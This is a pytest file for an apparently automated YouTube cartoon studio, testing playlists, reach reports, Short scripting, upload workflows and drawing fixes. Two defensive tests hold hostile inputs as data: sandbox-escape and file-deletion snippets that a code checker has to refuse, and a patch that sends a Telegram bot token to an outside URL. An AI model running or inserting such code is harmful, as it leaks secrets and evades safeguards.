"""Leftovers and breakages found by trying to break the studio (20 Dec 2026): odd AI answers, YouTube's numbers in
other units, half-finished calls, and the old cut-from-the-film Shorts showing up where the new Short exists."""
import copy
import json
import os
import sys

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

TM = os.path.join(ROOT, "episodes", "typingmind", "storyboard.json")


def tm():
    return json.load(open(TM, encoding="utf-8"))


# ------------------------------------------------------------------ playlists
def test_playlists_keep_what_was_made_when_a_later_call_fails(monkeypatch, tmp_path):
    """The theme's playlist call failed after "All stories" got the film: nothing was saved, so the retry filed the
    film into "All stories" again and made the theme playlist a second time."""
    from studio import playlists, ai
    monkeypatch.setattr(playlists, "FILE", str(tmp_path / "playlists.json"))
    monkeypatch.setattr(ai, "generate", lambda *a, **k: {"playlist": "Solo founders"})
    calls, fail = [], {"on": True}

    def api(method, url, q, body):
        if fail["on"] and url.endswith("playlistItems") and calls.count("playlistItems") == 1:
            raise RuntimeError("YouTube via Zapier: HTTP 500")
        calls.append(url.rsplit("/", 1)[1])
        return {"id": f"PL{len(calls) + 1}"} if url.endswith("playlists") else {}
    assert playlists.add("vid1", {"title": "Tony"}, api=api) == []
    fail["on"] = False
    assert playlists.add("vid1", {"title": "Tony"}, api=api) == [playlists.ALL, "Solo founders"]
    assert calls.count("playlists") == 2 and calls.count("playlistItems") == 2  # one of each per playlist, ever


def test_playlists_without_the_free_ai_still_file_into_all_stories(monkeypatch, tmp_path):
    from studio import playlists, ai
    monkeypatch.setattr(playlists, "FILE", str(tmp_path / "playlists.json"))

    def down(*a, **k):
        raise ai.AIUnavailable("429")
    monkeypatch.setattr(ai, "generate", down)
    api = lambda m, url, q, b: {"id": "PL1"} if url.endswith("playlists") else {}  # noqa: E731
    assert playlists.add("vid1", {"title": "Tony"}, api=api) == [playlists.ALL]


# ------------------------------------------------------------------ reach reports (YouTube's daily files)
def _reach(monkeypatch, tmp_path, reports, files):
    from studio import reach
    monkeypatch.setattr(reach, "FILE", str(tmp_path / "reach.json"))

    def fake(tok, url, raw=False):
        if url.endswith("/reportTypes"):
            return {"reportTypes": [{"id": "channel_reach_basic_a1"}]}
        if url.endswith("/jobs"):
            return {"jobs": [{"id": "J1", "reportTypeId": "channel_reach_basic_a1"}]}
        if url.endswith("/reports"):
            return {"reports": reports}
        return files[url].encode()
    monkeypatch.setattr(reach, "_get", fake)
    return reach


HEAD = "date,channel_id,video_id,video_thumbnail_impressions,video_thumbnail_impressions_ctr\n"


def test_a_backfilled_day_replaces_the_first_file_instead_of_counting_twice(monkeypatch, tmp_path):
    reach = _reach(monkeypatch, tmp_path, [
        {"id": "R1", "startTime": "2026-12-21T08:00:00Z", "createTime": "2026-12-22T01:00:00Z", "downloadUrl": "u1"},
        {"id": "R2", "startTime": "2026-12-21T08:00:00Z", "createTime": "2026-12-25T01:00:00Z", "downloadUrl": "u2"}],
        {"u1": HEAD + "20261221,C,V,300,0.05\n", "u2": HEAD + "20261221,C,V,320,0.05\n20261221,C,V,80,0.01\n"})
    assert reach.update("tok") == 2
    imp, ctr = reach.window("V", "2026-12-21", "2026-12-21")
    assert imp == 400 and abs(ctr - 4.2) < 0.01


def test_click_rate_unit_is_the_same_for_every_window(monkeypatch, tmp_path):
    """Percent files: a quiet week at 0.8% was read as a fraction (80%) next to a 1.5% week - the A/B test and the
    owner's menu then showed nonsense."""
    reach = _reach(monkeypatch, tmp_path, [{"id": "R1", "startTime": "2026-12-21", "downloadUrl": "u"}],
                   {"u": HEAD + "20261221,C,V,500,0.8\n20261228,C,V,500,1.5\n"})
    reach.update("tok")
    assert reach.window("V", "2026-12-21", "2026-12-21") == (500, 0.8)
    assert reach.window("V", "2026-12-28", "2026-12-28") == (500, 1.5)


def test_menu_shows_a_low_click_rate_as_it_is(monkeypatch, tmp_path):
    from studio import menu
    monkeypatch.setattr(menu, "ROOT", str(tmp_path))
    os.makedirs(tmp_path / "data")
    json.dump({"videos": [{"slug": "a", "title": "A film", "youtube_id": "Y", "results": {"views": 50, "ctr": 0.8}}]},
              open(tmp_path / "data" / "videos.json", "w"))
    out = menu.results({"videos": {}})
    assert "0.8% clicked" in out and "80.0%" not in out


def test_menu_shorts_counts_each_short_once_and_says_how_shorts_work_now(monkeypatch, tmp_path):
    from studio import menu, shorts_queue
    monkeypatch.setattr(menu, "ROOT", str(tmp_path))
    os.makedirs(tmp_path / "data")
    import datetime
    month = datetime.date.today().isoformat()[:7]
    monkeypatch.setattr(shorts_queue, "load", lambda: {"items": [
        {"id": "x-short-1", "status": "uploaded", "uploaded": month + "-02", "title": "clip"}]})
    json.dump({"videos": [
        {"slug": "x-short-1", "kind": "short", "youtube_id": "S1", "published": month + "-02", "title": "clip"},
        {"slug": "y-trailer", "kind": "short", "youtube_id": "S2", "published": month + "-03", "title": "own"}]},
        open(tmp_path / "data" / "videos.json", "w"))
    out = menu.shorts({"videos": {}})
    assert "Posted this month: 2" in out
    assert "best" not in out and "its own script" in out


# ------------------------------------------------------------------ old cut-from-the-film Shorts on drawn films
def test_no_extra_clip_shorts_are_queued_for_a_cartoon_film(monkeypatch, tmp_path):
    from studio import shorts_queue
    os.makedirs(tmp_path / "episodes" / "a")
    os.makedirs(tmp_path / "episodes" / "b")
    monkeypatch.setattr(shorts_queue, "ROOT", str(tmp_path))
    monkeypatch.setattr(shorts_queue, "Q", str(tmp_path / "q.json"))
    spec = [{"title": "A clip", "hook": "A clip", "segments": []}, "junk", {}]
    json.dump({"film": "a", "style": "cartoon", "shorts": spec}, open(tmp_path / "episodes" / "a" / "storyboard.json", "w"))
    json.dump({"film": "b", "shorts": spec}, open(tmp_path / "episodes" / "b" / "storyboard.json", "w"))
    assert shorts_queue.enqueue_film("a", "film-a-1")["items"] == []
    assert [i["id"] for i in shorts_queue.enqueue_film("b", "film-b-1")["items"]] == ["b-short-1"]


def test_cartoon_film_cut_makes_no_extra_clips_and_says_which_short_it_made(monkeypatch, tmp_path):
    from studio import trailer
    sb = {"film": "f", "style": "cartoon", "trailer": {"hook": "h", "segments": []},
          "shorts": [{"title": "old clip", "hook": "x", "segments": []}]}
    monkeypatch.setattr(trailer.SB, "load", lambda slug: copy.deepcopy(sb))
    made = []
    monkeypatch.setattr(trailer, "build", lambda slug, fd, od, spec=None, name="trailer_short": made.append(name)
                        or name)
    monkeypatch.setattr(trailer, "build_story", lambda slug, od: os.path.join(od, "f_trailer_short.mp4"))
    trailer.build_all("x", str(tmp_path), str(tmp_path))
    assert made == [] and open(tmp_path / "short_source.txt").read().strip() == "own"

    def no_story(slug, od):
        raise RuntimeError("no voices")
    monkeypatch.setattr(trailer, "build_story", no_story)
    trailer.build_all("x", str(tmp_path), str(tmp_path))
    assert made == ["trailer_short"] and open(tmp_path / "short_source.txt").read().strip() == "cut"


# ------------------------------------------------------------------ the Short's own script vs the old trailer plan
def test_short_planners_survive_wrong_shapes_from_the_ai():
    from studio import short_plan as SP
    sb = tm()
    odd = [{"parts": {"lines": ["A01"]}}, {"parts": [{"lines": [["A01"], {"x": 1}], "label": 5}]},
           {"hook": ["x"], "parts": "A01"}]
    for r in odd:
        assert SP.clean(sb, r) is None
    odd = [{"scenes": {"set": "d01"}}, {"scenes": [{"set": ["d01"], "lines": []}]},
           {"scenes": [{"set": "d01", "who": ["tony"], "lines": {"spk": "narr"}}]},
           {"scenes": [{"set": "d01", "lines": [{"spk": ["tony"], "line": "Tony built it.", "mood": {"a": 1},
                                                 "act": [["shrug"], {"x": 1}]}]}]}]
    for r in odd:
        assert SP.clean_story(sb, r) is None  # (too short to be a Short; never a crash)


def test_check_score_survives_a_number_instead_of_a_list(monkeypatch):
    from studio import short_plan as SP
    monkeypatch.setattr(SP, "ask", lambda *a, **k: {"clarity": 9, "pull": 9, "confusing": 3})
    sb = tm()
    tr = {"hook": "h", "end": "e", "segments": [[[sb["lines"][0]["id"]], "crop", 0.5, None]]}
    assert SP.check(sb, tr) == (9.0, "")


def test_a_broken_fallback_trailer_never_fails_a_film_that_has_its_own_short():
    from studio import storyboard as SB
    sb = tm()
    base = set(SB.check(copy.deepcopy(sb), draft=True))
    for bad in ({"hook": "h", "segments": [["A01"], "crop"]}, {"hook": "h", "segments": [[[["A01"]], "crop"]]},
                "a string", {"hook": "h", "segments": {"a": 1}}):
        b = copy.deepcopy(sb)
        b["trailer"] = bad
        b.pop("short", None)
        assert set(SB.check(b, draft=True)) - base, bad  # reported, never a crash
        b["short"] = {"hook": "h", "lines": [{"id": "S01", "spk": "narr", "text": "x", "sub": "x"}], "beats": []}
        assert set(SB.check(b, draft=True)) - base == set(), bad


def test_merging_same_place_sets_also_moves_the_shorts_own_scenes():
    """The Short's own scenes still named a set that the merge removed: the Short was drawn on a missing set (or
    fell back to a clip from the film)."""
    from studio import screenwriter as W
    sb = {"shots": {"a01": {"set": True, "prompt": "A cramped student bedroom in Hanoi, 2021. A bed."},
                    "a02": {"set": True, "prompt": "A cramped student bedroom in Hanoi, 2021. Posters, rain."}},
          "beats": [{"shots": ["a02"], "lines": ["A01"]}],
          "short": {"beats": [{"shots": ["a02"], "lines": ["S01"]}, "junk"]}}
    sb = W.merge_same_places(sb)
    assert sb["short"]["beats"][0]["shots"] == ["a01"] and set(sb["shots"]) == {"a01"}


def test_raw_fallback_trailer_from_the_ai_is_checked():
    from studio import screenwriter as W
    ids = {"A01", "A02"}
    assert W.usable_trailer({"hook": "h", "segments": [[["A01", "A02"], "crop", 0.5, None]]}, ids)
    for bad in (None, "x", {"hook": "h"}, {"hook": "", "segments": [[["A01"], "crop"]]},
                {"hook": "h", "segments": [[["A09"], "crop"]]}, {"hook": "h", "segments": [["A01", "crop"]]},
                {"hook": "h", "segments": [[[["A01"]], "crop"]]}):
        assert not W.usable_trailer(bad, ids), bad


def test_remaking_a_cartoon_short_writes_a_new_script_first(monkeypatch):
    from studio import remake, short_plan
    sb = tm()
    sb["style"] = "cartoon"
    own = {"hook": "new", "end": "e", "lines": [{"id": "S01"}, {"id": "S02"}], "beats": []}

    def plan_breaks(*a, **k):
        raise TypeError("unhashable type: 'list'")
    monkeypatch.setattr(short_plan, "plan", plan_breaks)  # (the old clip planner must not stop the new Short)
    monkeypatch.setattr(short_plan, "write_story", lambda sb, note=None: own)
    out = remake.trailer("typingmind", sb, "clearer")
    assert out["own_lines"] == ["S01", "S02"] and sb["short"] is own
    # no usable new script: the step fails (and is retried) instead of quietly making the same Short again
    monkeypatch.setattr(short_plan, "write_story", lambda sb, note=None: None)
    monkeypatch.setattr(short_plan, "plan", lambda sb, note=None: {"hook": "clip", "segments": []})
    sb2 = tm()
    sb2["style"] = "cartoon"
    with pytest.raises(RuntimeError):
        remake.trailer("typingmind", sb2, "clearer")


# ------------------------------------------------------------------ the builder
def test_builder_refuses_system_access_through_an_engine_module():
    from studio import builder
    ok = 'DESCRIBE = "x"\nKIND = "x"\n\ndef draw(ctx, show, u):\n    from engine import shows as SH\n    SH.card(ctx, 0, 0, 9, 9, SH.INK)\n'
    assert builder.safe("engine/extras/xx_ok.py", ok) is None
    for sneaky in ("    SH.os.unlink('data/state.json')", "    SH.sys.modules.clear()", "    __builtins__['print']",
                   "    open('data/state.json').read()", "    ().__class__.__bases__[0].__subclasses__()"):
        assert builder.safe("engine/extras/xx_ok.py", ok + sneaky + "\n"), sneaky


def test_builder_keeps_the_owners_idea_when_the_free_ai_is_out(monkeypatch, tmp_path):
    from studio import builder, ai, notify, strategist
    pb = {"rules": [], "needs_build": []}
    monkeypatch.setattr(builder, "playbook", lambda: (strategist, pb))
    monkeypatch.setattr(strategist, "save_playbook", lambda p: None)
    told = []
    monkeypatch.setattr(notify, "telegram", lambda t, **k: told.append(t))

    def down(*a, **k):
        raise ai.AIUnavailable("every free AI is out (429)")
    monkeypatch.setattr(ai, "generate", down)
    item = builder.main("a ticking countdown timer")
    assert item in pb["needs_build"] and item["state"] == "open" and "AIUnavailable" in item["last_problem"]
    assert not told
    pb["built_day"] = None  # (the same idea again tomorrow: parked after 2 failed days, and the owner hears it)
    item2 = dict(item)
    pb["needs_build"] = [item2]
    builder.main()
    assert item2["state"] == "parked" and told and "couldn't build your idea" in told[0]


def test_workflows_start_and_take_the_owners_build_and_never_upload_from_an_old_checkout():
    import yaml
    b = open(os.path.join(ROOT, ".github", "workflows", "builder.yml")).read()
    assert 'event_name }}" != "schedule"' in b and "git rm -q ops/BUILD" in b
    up = yaml.safe_load(open(os.path.join(ROOT, ".github", "workflows", "film_upload.yml")))
    assert up["jobs"]["upload"]["steps"][0].get("with", {}).get("ref") == "main"
    sh = yaml.safe_load(open(os.path.join(ROOT, ".github", "workflows", "shorts_upload.yml")))
    assert sh.get("concurrency") and sh["jobs"]["upload"]["steps"][0].get("with", {}).get("ref") == "main"


# ------------------------------------------------------------------ the doctor
def test_doctor_cannot_reach_tests_or_youtube_code_or_sneak_in_network_access(tmp_path, monkeypatch):
    from studio import doctor
    monkeypatch.setattr(doctor, "ROOT", str(tmp_path))
    os.makedirs(tmp_path / "studio")
    os.makedirs(tmp_path / "tests")
    (tmp_path / "studio" / "x.py").write_text("TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN')\nA = 1\n")
    (tmp_path / "tests" / "test_x.py").write_text("assert 1 == 2\n")
    for bad in ([{"path": "studio/../tests/test_x.py", "search": "1 == 2", "replace": "1 == 1"}],
                [{"path": "studio/abtest.py", "search": "a", "replace": "b"}],
                [{"path": "studio/builder.py", "search": "a", "replace": "b"}],
                [{"path": "studio/x.py", "search": "TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN')",
                  "replace": "TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN'); urllib.request.urlopen('http://x?' + TOKEN)"}]):
        with pytest.raises(ValueError):
            doctor.apply(bad)
    assert (tmp_path / "tests" / "test_x.py").read_text() == "assert 1 == 2\n"
    assert doctor.apply([{"path": "studio/x.py", "search": "A = 1", "replace": "A = 2  # doctor: why"}]) == ["studio/x.py"]


def test_the_shorts_own_lines_never_play_an_old_recording(tmp_path):
    """After "Make it again: Short" a line whose new recording failed still had the OLD recording from the first
    film job (same id S05): the Short would say other words than its captions."""
    import numpy as np
    import soundfile as sf
    from studio import trailer
    os.makedirs(tmp_path / "voice")
    sb = {"short": {"lines": [{"id": "S01", "text": "Tony built a chat app in one day."},
                              {"id": "S02", "text": "Within a week, it made money."}]}}
    for lid in ("S01", "S02"):
        sf.write(str(tmp_path / "voice" / f"{lid}.wav"), np.zeros(2400, np.float32), 24000)
    qc = {"S01": {"heard": "Tony built a chat app in one day", "score": 0.95},
          "S02": {"heard": "Within a week it made money", "score": 0.9}}
    json.dump(qc, open(tmp_path / "voice" / "qc.json", "w"))
    assert set(trailer.story_voices(sb, str(tmp_path))) == {"S01", "S02"}
    qc["S02"]["heard"] = "He quit his job at the bank and moved to Saigon"  # the line's old words
    json.dump(qc, open(tmp_path / "voice" / "qc.json", "w"))
    assert trailer.story_voices(sb, str(tmp_path)) is None


def test_a_number_heard_as_digits_still_matches_its_line(tmp_path):
    import numpy as np
    import soundfile as sf
    from studio import trailer
    os.makedirs(tmp_path / "voice")
    sb = {"short": {"lines": [{"id": "S01", "text": "Twenty-two thousand dollars.", "sub": "$22,000."}]}}
    sf.write(str(tmp_path / "voice" / "S01.wav"), np.zeros(2400, np.float32), 24000)
    json.dump({"S01": {"heard": "$22,000."}}, open(tmp_path / "voice" / "qc.json", "w"))
    assert trailer.story_voices(sb, str(tmp_path))


def test_a_video_youtube_has_no_numbers_for_keeps_its_last_results(monkeypatch, tmp_path):
    from studio import analytics as A, variety, thumb_plan
    led = {"videos": [{"slug": "a", "kind": "long", "title": "A", "made": "2026-12-01", "published": "2026-12-01",
                       "youtube_id": "GONE", "recipe": {}, "results": {"views": 900, "avg_view_pct": 41}}]}
    monkeypatch.setattr(variety, "load_ledger", lambda: led)
    saved = []
    monkeypatch.setattr(variety, "save_ledger", lambda l: saved.append(json.loads(json.dumps(l))))
    monkeypatch.setattr(variety, "learn", lambda l: l)
    monkeypatch.setattr(thumb_plan, "learn", lambda l: l)
    monkeypatch.setattr(A, "token", lambda: "tok")
    monkeypatch.setattr(A, "results_for", lambda tok, vid, pub: {"views": 0, "retention": []})
    monkeypatch.setattr(A, "telegram", lambda m: None)
    for name in ("thumb_lessons", "short_lessons"):
        monkeypatch.setattr(A, name, lambda l: None)
    monkeypatch.setattr(variety, "report", lambda l: "")
    monkeypatch.setattr(variety, "choose", lambda l: {})
    monkeypatch.setattr(thumb_plan, "thumb_scores", lambda l: {})
    from studio import reach
    monkeypatch.setattr(reach, "update", lambda *a: 0)
    A.main()
    assert saved[0]["videos"][0]["results"]["views"] == 900


def test_ab_test_of_a_scheduled_film_starts_when_it_went_public(monkeypatch):
    import datetime
    from studio import abtest
    monkeypatch.setattr(abtest, "other_thumb", lambda v, sb, st: ("u", "2"))
    acts = []
    monkeypatch.setattr(abtest, "set_thumb", lambda v, url: acts.append(url))
    v = {"slug": "typingmind", "title": "T", "youtube_id": "Y", "published": "2026-12-18",
         "publish_at": "2026-12-21T14:00:00Z"}
    for i in range(0, 7):
        abtest.step(v, None, {}, datetime.date(2026, 12, 18) + datetime.timedelta(days=i))
    assert acts == [] and v["test"]["since"] == "2026-12-21"
    abtest.step(v, None, {}, datetime.date(2026, 12, 25))
    assert acts == ["u"]


def test_zapier_odd_reply_shapes(monkeypatch):
    from studio import zapier
    monkeypatch.setattr(zapier, "connection", lambda: "C1")
    replies = []
    monkeypatch.setattr(zapier, "tool", lambda name, args: replies.pop(0))
    replies[:] = [[{"status": "200", "body": "{\"items\": []}"}]]  # a bare list, the status as text
    assert zapier.youtube_get("https://www.googleapis.com/youtube/v3/videos") == {"items": []}
    replies[:] = [{"results": [{"status": "404", "body": "not found"}]}]
    with pytest.raises(RuntimeError, match="404"):
        zapier.youtube_get("https://www.googleapis.com/youtube/v3/videos")
    replies[:] = [{"results": [{"status": 200, "body": ""}]}, {"results": "oops"}]
    assert zapier.youtube_get("u") == {} and zapier.youtube_get("u") == {}
    monkeypatch.setattr(zapier, "public_url", lambda p, tag=None: "https://files.invalid/x.mp4")
    got, labels = [], []
    monkeypatch.setattr(zapier, "finish", lambda *a, **k: labels.append(a[0]))
    replies[:] = [[{"id": "VID1"}]]
    assert zapier.upload("x.mp4", "T", "D", [], on_id=got.append) == "VID1" and got == ["VID1"] == labels


def test_a_calendar_short_whose_upload_reply_was_lost_is_found_not_posted_again(monkeypatch, tmp_path):
    from studio import shorts_queue, upload as U, variety, zapier
    monkeypatch.setattr(shorts_queue, "ROOT", str(tmp_path))
    monkeypatch.setattr(shorts_queue, "Q", str(tmp_path / "q.json"))
    monkeypatch.setattr(variety, "load_ledger", lambda: {"videos": []})
    monkeypatch.setattr(variety, "save_ledger", lambda l: None)
    monkeypatch.setattr(U, "api_upload_allowed", lambda: False)
    monkeypatch.setenv("ZAPIER_MCP_URL", "https://zapier.invalid/mcp")
    json.dump({"items": [{"id": "b-short-1", "kind": "cutdown", "film": "b", "title": "A clip", "status": "queued"}]},
              open(tmp_path / "q.json", "w"))
    uploads, finished = [], []

    def lost(*a, **k):
        uploads.append(a[2])
        raise TimeoutError("timed out")
    monkeypatch.setattr(U, "upload_video", lost)
    with pytest.raises(TimeoutError):
        shorts_queue.upload("b-short-1", "x.mp4")
    monkeypatch.setattr(zapier, "find_upload", lambda title: "S9" if title == "A clip #shorts" else None)
    monkeypatch.setattr(zapier, "finish", lambda vid, *a, **k: finished.append(vid))
    assert shorts_queue.upload("b-short-1", "x.mp4") == "S9"
    assert uploads == ["A clip #shorts"] and finished == ["S9"]


def test_new_title_survives_a_list_answer(monkeypatch, tmp_path):
    from studio import remake, ai
    monkeypatch.setattr(remake, "ROOT", str(tmp_path))
    os.makedirs(tmp_path / "episodes" / "x")
    (tmp_path / "episodes" / "x" / "description.md").write_text("TITLE\nOld title\n\nDESCRIPTION\nOld.\n")
    monkeypatch.setattr(ai, "generate", lambda *a, **k: [{"title": "A new honest title", "description": "New."}])
    sb = {"title": "Old title", "lines": [{"text": "hi"}], "recap": []}
    assert remake.title_desc("x", sb, ["title"], "punchier")[0] == "A new honest title"


def test_the_upload_step_can_reach_the_free_ai_for_its_themed_playlist():
    """playlists.add (called by studio/upload.py) asks the free AI which themed playlist a film belongs in. The
    upload step had no AI keys, so every film went only into "All stories" and never into a themed playlist."""
    import yaml
    up = yaml.safe_load(open(os.path.join(ROOT, ".github", "workflows", "film_upload.yml")))
    step = next(s for s in up["jobs"]["upload"]["steps"] if "studio/upload.py" in (s.get("run") or ""))
    env = set(step.get("env") or {})
    assert {"GEMINI_API_KEY", "GROQ_API_KEY", "OPENROUTER_API_KEY"} <= env, env


def test_the_builders_save_step_never_commits_a_feature_that_was_not_kept():
    """A try writes its file into engine/extras before it is checked; if the run is killed (time limit, crash) the
    file stays. The Save step ran `git add engine/extras`, so an unchecked feature was committed and every film loaded
    it. Kept features are staged by studio/builder.py itself (git add <its path>)."""
    import yaml
    wf = yaml.safe_load(open(os.path.join(ROOT, ".github", "workflows", "builder.yml")))
    save = next(s for s in wf["jobs"]["build"]["steps"] if s.get("name") == "Save")["run"]
    assert "engine/extras" not in save.replace("git add -u engine/extras", "")
    src = open(os.path.join(ROOT, "studio", "builder.py")).read()
    assert 'subprocess.run(["git", "add", feat["path"]]' in src


def test_thumbnail_test_starts_from_the_thumbnail_really_on_youtube(monkeypatch, tmp_path):
    """With no owner pick, the upload used thumbnail.png = the AI's choice (thumb_choice.json "chosen"). The test
    assumed option 1 was on YouTube: with the AI's choice 2 it "tested" option 2 against itself, wrote a wrong
    lesson, and on a loss swapped in option 1, which never went out."""
    from studio import abtest, zapier
    os.makedirs(tmp_path / "episodes" / "f1")
    json.dump({"chosen": 2, "options": [{"n": 1}, {"n": 2}]}, open(tmp_path / "episodes" / "f1" / "thumb_choice.json", "w"))
    monkeypatch.setattr(abtest, "ROOT", str(tmp_path))
    monkeypatch.setattr(zapier, "public_url", lambda name, tag=None: f"https://x/{name}")
    url, alt = abtest.other_thumb({"slug": "f1"}, {}, {})
    assert alt == "1" and url.endswith("thumbnail_1.jpg")
    assert abtest.current_thumb({"slug": "f1"}, {"thumbnail_pick": 3}) == "3"  # the owner's pick wins


def test_nobody_is_drawn_on_top_of_somebody_else():
    """21 Dec 2026: at home only one person sits; Ben's desk became "right", the same place as Leo's right desk."""
    from engine.cartoon import resolve_spots
    from engine.cartoon_spec import SPOTS
    for who in ({"leo": "desk_right", "ben": "desk"}, {"ben": "desk", "leo": "desk_right"},
                {"leo": "desk_left", "ben": "desk_right"}, {"a": "right", "b": "right", "c": "desk_right"},
                {"a": "left", "b": "desk_left", "c": "back_left", "d": "centre"}):
        for work in (True, False):
            xs = sorted(SPOTS[s][0] for s, _ in resolve_spots(who, work).values())
            assert len(xs) == len(who)
            if len(who) <= 3:
                assert all(b - a >= 0.19 for a, b in zip(xs, xs[1:])), (who, work, xs)


def test_a_saved_look_belongs_to_one_real_person(tmp_path, monkeypatch):
    """21 Dec 2026: looks were saved under the short id ("ben") at a path no workflow committed."""
    from studio import designer
    monkeypatch.setattr(designer, "BANK", str(tmp_path / "bank.json"))
    one = {"chars": {"ben": {"name": "Ben Cera", "fictional": False, "desc": "30s, messy brown hair, t-shirt"}}}
    first = designer.design_cast(one)["chars"]["ben"]["design"]
    again = designer.design_cast({"chars": {"ben": {"name": "Ben Cera", "fictional": False, "desc": "bald, blazer"}}})
    assert again["chars"]["ben"]["design"] == first  # the same real person looks the same
    other = designer.design_cast({"chars": {"ben": {"name": "Ben Ortiz", "fictional": False,
                                                    "desc": "40s, bald, blazer, glasses"}}})
    assert other["chars"]["ben"]["design"] != first  # another Ben never inherits it
    fake = designer.design_cast({"chars": {"ben": {"name": "Ben Cera", "fictional": True, "desc": "bald, blazer"}}})
    assert fake["chars"]["ben"]["design"] != first
    assert os.path.exists(designer.BANK) and "ben cera" in json.load(open(designer.BANK))


def test_the_friend_is_always_leo():
    """Owner 21 Dec 2026: the same friend in every film, with one look and one voice."""
    from studio import screenwriter as W
    comp = W.companion()
    assert comp and comp["id"] == "leo" and os.path.exists(os.path.join(W.ROOT, "voice_bank", comp["voice"]))
    sp = {"characters": [{"id": "sam", "name": "Sam", "real": False, "look": "hoodie"},
                         {"id": "leo", "name": "Leo Park", "real": True},
                         {"id": "zoe", "name": "Zoe", "real": False}]}
    out = W.use_companion(sp)["characters"]
    ids = [c["id"] for c in out]
    assert ids.count("leo") == 1 and "zoe" not in ids and "sam" not in ids
    leo = next(c for c in out if c["id"] == "leo")
    assert leo["name"] == "Leo" and not leo["real"] and leo["look"] == comp["look"]
    assert "LEO" in W.companion_rule()


def test_a_drawing_fix_during_a_cut_redraws_before_review(monkeypatch):
    from studio import conductor as C
    calls = []
    monkeypatch.setattr(C, "start_cut", lambda st, slug: calls.append(slug))
    monkeypatch.setattr(C, "say", lambda *a, **k: None)
    st = {"videos": {"f": {"step": "cut", "kaggle_tag": "k"}}}
    C._adopt_one(st, {"recut": "f", "say": "redrawing"})
    assert st["videos"]["f"]["recut_after"] and not calls
    C.send_review(st["videos"]["f"], "f")
    assert calls == ["f"] and "recut_after" not in st["videos"]["f"]


def test_a_redraw_queued_during_a_recut_is_not_skipped(monkeypatch, tmp_path):
    """21 Dec 2026: a recut that already had thumbnails went straight to review and skipped the queued redraw."""
    from studio import conductor as C
    calls = []
    monkeypatch.setattr(C, "start_cut", lambda st, slug: calls.append(slug))
    monkeypatch.setattr(C, "say", lambda *a, **k: None)
    st = {"videos": {"f": {"step": "film_review", "kaggle_tag": "k", "recut_after": True}}}
    C._adopt_one(st, {"recut": "f"})
    assert calls == ["f"] and "recut_after" not in st["videos"]["f"]  # (one redraw, never two)
